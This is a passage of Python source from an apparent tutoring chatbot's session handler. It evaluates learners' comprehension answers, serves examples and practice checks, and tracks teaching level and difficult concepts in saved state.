                "follow_ups": ["Reply 'continue'", "Reply 'show example'", "Reply 'practice'"],
            }

        # ---------------------------------------------------------------------
        # 5. Comprehension Check Evaluation (if pending)
        # ---------------------------------------------------------------------
        pending_q = state.get("pending_check_question")
        pending_ans = state.get("pending_check_answer")
        is_side_query = text.endswith("?") or any(low.startswith(w) for w in ("what", "why", "how", "who", "where", "when", "can", "could", "tell me", "explain"))

        if is_side_query and state.get('root_topic'):
            from .teaching_session import get_side_question_answer
            side=get_side_question_answer(text,state['root_topic'])
            other=resolve_curriculum(text)
            if not side and other and covers_authored_intro(other,text) and resolve_curriculum(state['root_topic'])!=other:
                side='### Side question: '+other.title+'\n\n'+other.beginner_explanation+'\n\nReply go back to return to '+state['root_topic']
            if side:
                state['sub_concept']=None;state['pending_check_question']=None;state['pending_check_answer']=None
                self.save_state(state)
                return dict(handled=True,response=side,root_topic=state['root_topic'],sub_concept=None,new_level=state['teaching_level'],stage='side_question')

        if pending_q and pending_ans and not is_side_query and not self.is_example_request(text) and not self.is_understanding(text) and low not in ("practice","quiz","quiz me","test me","continue"):
            is_correct = validate_comprehension_answer(text, pending_q, pending_ans)

            state["pending_check_question"] = None
            state["pending_check_answer"] = None

            if is_correct:
                curr_lvl = state.get("teaching_level", TeachingLevel.BEGINNER.value)
                new_lvl = curr_lvl

                state["teaching_level"] = new_lvl
                current_concept = state.get("sub_concept") or state.get("root_topic") or "Current Concept"
                completed = set(state.get("completed_concepts", []))
                # A single formative answer cannot establish concept completion.
                state["completed_concepts"] = list(completed)
                state["progression_stage"] = ProgressionStage.PRACTICE.value
                self.save_state(state)

                curriculum=resolve_curriculum(state.get('root_topic',''))
                sub=curriculum.sub_concepts.get(state.get('sub_concept')) if curriculum else None
                takeaway=sub.explanation if sub else (curriculum.beginner_explanation if curriculum else 'This checks one idea; it does not establish mastery.')
                level_note = f" (Graduating you to **{new_lvl.upper()}** level!)" if new_lvl != curr_lvl else ""

                return {
                    "handled": True,
                    "response": (
                        f"### ✅ Exactly Correct!{level_note}\n\n"
                        f"Great work! You correctly identified: **{pending_ans}**.\n\n"
                        f"**Key Takeaway**: {takeaway}\n\n"
                        f"Now that you grasp this concept, here is how we can take the next step:\n"
                        f"- Reply **'practice'** for a hands-on exercise.\n"
                        f"- Reply **'show example'** to see a more advanced pattern.\n"
                        f"- Reply **'continue'** to advance the lesson."
                    ),
                    "new_level": new_lvl,
                    "root_topic": state["root_topic"],
                    "sub_concept": state["sub_concept"],
                    "stage": ProgressionStage.PRACTICE.value,
                    "follow_ups": ["Reply 'practice'", "Reply 'show example'", "Reply 'continue'"],
                }
            else:
                state["teaching_level"] = TeachingLevel.BEGINNER.value
                difficult = set(state.get("difficult_concepts", []))
                difficult.add(state.get("sub_concept") or state.get("root_topic") or "Concept")
                state["difficult_concepts"] = list(difficult)
                self.save_state(state)

                return {
                    "handled": True,
                    "response": (
                        f"### 💡 Gentle Clarification\n\n"
                        f"Not quite — the expected answer was **'{pending_ans}'**.\n\n"
                        f"- Would you like to review this with a simpler analogy? (Reply **'x.x'**)\n"
                        f"- Or would you like to see another concrete example? (Reply **'show example'**)"
                    ),
                    "new_level": TeachingLevel.BEGINNER.value,
                    "root_topic": state["root_topic"],
                    "sub_concept": state["sub_concept"],
                    "stage": ProgressionStage.EXPLAIN.value,
                    "follow_ups": ["Reply 'x.x' for simplification", "Reply 'show example'", "Reply 'try again'"],
                }

        # ---------------------------------------------------------------------
        # 6. "Show me an example" / Example Request
        # ---------------------------------------------------------------------
        if self.is_example_request(text):
            active_sub = state.get("sub_concept")
            active_root = state.get("root_topic") or current_topic or ""
            curriculum = resolve_curriculum(active_root) if active_root else None
            state["example_index"] = state.get("example_index", 0) + 1
            ex_idx = state["example_index"]
            is_another = "another" in low or "different" in low or ex_idx > 1

            if active_sub and curriculum and active_sub in curriculum.sub_concepts:
                sub_data = curriculum.sub_concepts[active_sub]
                state["pending_check_question"] = sub_data.comprehension_question
                state["pending_check_answer"] = sub_data.expected_answer
                state["progression_stage"] = ProgressionStage.EXAMPLE.value
                self.save_state(state)

                resp = (
                    f"### 💻 Concrete Example: `{sub_data.name}` in Action\n\n"
                    f"Here is a clean, minimal demonstration of `{sub_data.name}` for {active_root}:\n\n"
                    f"{sub_data.example_code}\n\n"
                    f"--- \n"
                    f"#### {sub_data.comprehension_question}\n"
                    f"*Reply with your answer to check your understanding!*"
                )
                return {
                    "handled": True,
                    "response": resp,
                    "new_level": state["teaching_level"],
                    "root_topic": active_root,
                    "sub_concept": active_sub,
                    "stage": ProgressionStage.EXAMPLE.value,
                    "follow_ups": ["Reply with your answer", "Reply 'practice'", "Reply 'go back'"],
                }
            elif curriculum:
                state["pending_check_question"] = curriculum.comprehension_question
                state["pending_check_answer"] = curriculum.expected_answer
                state["progression_stage"] = ProgressionStage.EXAMPLE.value
                self.save_state(state)

                if is_another and curriculum.secondary_example:
                    example_to_show = curriculum.secondary_example
                    example_title = f"{curriculum.title} (Alternative Example)"
                else:
                    example_to_show = curriculum.default_example
                    example_title = curriculum.title

                resp = (
                    f"### 💻 Concrete Example: {example_title}\n\n"
                    f"{example_to_show}\n\n"
                    f"--- \n"
                    f"#### {curriculum.comprehension_question}\n"
                    f"*Reply with your answer to check your understanding!*"
                )
                return {
                    "handled": True,
                    "response": resp,
                    "new_level": state["teaching_level"],
                    "root_topic": active_root,
                    "sub_concept": active_sub,
                    "stage": ProgressionStage.EXAMPLE.value,
                    "follow_ups": ["Reply with your answer", "Reply 'practice'", "Reply 'go back'"],
                }

        # ---------------------------------------------------------------------
        # 8. Understanding Confirmation ("I understand" / "Got it")
        # ---------------------------------------------------------------------
        if low in ('practice','quiz','quiz me','test me','continue'):
            curriculum=resolve_curriculum(state.get('root_topic',''))
            if curriculum:
                state['pending_check_question']=curriculum.comprehension_question
                state['pending_check_answer']=curriculum.expected_answer
                self.save_state(state)
                return dict(handled=True,response='### Practice check\n\n'+curriculum.comprehension_question+'\n\nExplain your reasoning. This checks one idea, not mastery.',root_topic=state['root_topic'],sub_concept=state.get('sub_concept'),new_level=state['teaching_level'],stage='comprehension_check')

        if self.is_understanding(text):
            curr_lvl = state.get("teaching_level", TeachingLevel.BEGINNER.value)
            new_lvl = curr_lvl
            state["teaching_level"] = new_lvl
            active_concept = state.get("sub_concept") or state.get("root_topic") or "Concept"
            completed = set(state.get("completed_concepts", []))
            # A self-report is not independent evidence of comprehension.
            state["completed_concepts"] = list(completed)
            self.save_state(state)

            return {
                "handled": True,
                "response": (
                    f"### 🌟 Ready for practice: `{active_concept}`\n\n"
                    f"Your level remains **{new_lvl.upper()}** until demonstrated practice supports a change.\n\n"
                    f"Ready for the next step in our lesson?\n"
                    f"- Reply **'continue'** to advance to the next concept.\n"
                    f"- Reply **'practice'** for a more challenging exercise.\n"
                    f"- Reply **'go back'** to return to the parent lesson."
                ),
                "new_level": new_lvl,
                "root_topic": state["root_topic"],
                "sub_concept": state["sub_concept"],
                "stage": ProgressionStage.PRACTICE.value,
                "follow_ups": ["Reply 'continue'", "Reply 'practice'", "Reply 'go back'"],
            }

        # Not deterministically handled -> let tutor pipeline / Qwen handle with enriched context
        return {
            "handled": False,
            "new_level": state.get("teaching_level", current_level),
            "root_topic": state.get("root_topic", ""),
            "sub_concept": state.get("sub_concept"),
            "stage": state.get("progression_stage", ProgressionStage.INTRODUCE.value),
            "follow_ups": [],
        }
